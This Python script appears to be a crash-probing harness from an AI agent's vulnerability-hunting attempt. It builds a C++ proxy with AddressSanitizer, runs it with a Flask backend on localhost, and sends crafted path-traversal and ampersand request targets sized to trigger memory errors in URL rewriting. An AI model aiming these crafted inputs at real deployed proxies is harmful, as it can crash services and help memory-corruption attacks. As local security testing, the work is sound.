#!/usr/bin/env python3
from __future__ import annotations

import os
import socket
import subprocess
import time
from pathlib import Path


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
BUILD = ATT / "asan-build"
PROXY = BUILD / "P1gROXY"
OUT = ATT / "sso_redirect_outputs"
LOG = ATT / "sso_redirect_asan.log"


def build_proxy() -> None:
    if PROXY.exists():
        return
    BUILD.mkdir(parents=True, exist_ok=True)
    subprocess.run([
        "cmake", "-S", str(SRC / "services/proxy"), "-B", str(BUILD),
        "-DCMAKE_BUILD_TYPE=Debug",
        "-DCMAKE_CXX_FLAGS=-fsanitize=address,undefined -fno-omit-frame-pointer",
        "-DCMAKE_EXE_LINKER_FLAGS=-fsanitize=address,undefined",
    ], check=True)
    subprocess.run(["cmake", "--build", str(BUILD), "--parallel", "2"], check=True)


def recv_all(port: int, target: bytes) -> bytes:
    req = b"GET " + target + b" HTTP/1.1\r\nHost: edge.local\r\nAccept: text/html\r\nConnection: close\r\n\r\n"
    data = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.settimeout(3)
        s.sendall(req)
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
    return bytes(data)


def start_backend() -> subprocess.Popen[bytes]:
    env = os.environ.copy()
    env.update({
        "PYTHONPATH": str(SRC / "services/warehousehub"),
        "FLASK_RUN_FROM_CLI": "false",
    })
    return subprocess.Popen([
        "python3", "-m", "flask", "--app", "app.app:app", "run",
        "--host", "127.0.0.1", "--port", "15081",
    ], cwd=SRC, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)


def start_proxy() -> subprocess.Popen[bytes]:
    env = os.environ.copy()
    env.update({
        "P1GROXY_LISTEN_HOST": "127.0.0.1",
        "P1GROXY_LISTEN_PORT": "18080",
        "P1GROXY_UPSTREAM_HOST": "127.0.0.1",
        "P1GROXY_UPSTREAM_PORT": "15081",
        "P1GROXY_SOCKET_TIMEOUT_SECONDS": "3",
        "ASAN_OPTIONS": "abort_on_error=1:detect_leaks=0:symbolize=1",
    })
    return subprocess.Popen([str(PROXY)], cwd=ATT, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)


def main() -> int:
    OUT.mkdir(exist_ok=True)
    build_proxy()
    # Targets chosen so rewritten attribute values sit around libstdc++ SSO capacity.
    targets = [
        b"/static//..//&//",
        b"/static//..//&&//",
        b"/static//..//&&&//",
        b"/static//..//&/x//",
        b"/static//..//&/xx//",
        b"/static//..//&/xxx//",
        b"/static//..//&/xxxx//",
        b"/static//..//A&//",
        b"/static//..//AA&//",
        b"/static//..//AAA&//",
        b"/static//..//AAAA&//",
        b"/static//..//AAAAA&//",
        b"/static//..//AAAAAA&//",
        b"/static//..//AAAAAAA&//",
    ]
    lines: list[str] = []
    for idx, target in enumerate(targets):
        backend = start_backend()
        time.sleep(1.0)
        proxy = start_proxy()
        time.sleep(0.3)
        try:
            try:
                resp = recv_all(18080, target)
            except Exception as e:
                resp = f"CLIENT_ERROR {type(e).__name__}: {e}".encode()
            time.sleep(0.5)
            rc = proxy.poll()
            if rc is None:
                proxy.terminate()
                try:
                    proxy.wait(timeout=1)
                except subprocess.TimeoutExpired:
                    proxy.kill()
            proxy_log = proxy.stdout.read() if proxy.stdout else b""
            (OUT / f"{idx:02d}_resp.bin").write_bytes(resp)
            (OUT / f"{idx:02d}_proxy.log").write_bytes(proxy_log)
            first = resp.split(b"\r\n", 1)[0].decode("latin1", "replace")
            asan = b"ERROR: AddressSanitizer" in proxy_log or b"runtime error:" in proxy_log
            lines.append(f"{idx:02d} target={target!r} rc={rc} first={first!r} asan={asan} resp_bytes={len(resp)} log_bytes={len(proxy_log)}")
        finally:
            if proxy.poll() is None:
                proxy.kill()
            backend.terminate()
            try:
                backend.wait(timeout=1)
            except subprocess.TimeoutExpired:
                backend.kill()
    LOG.write_text("\n".join(lines) + "\n")
    print(LOG.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
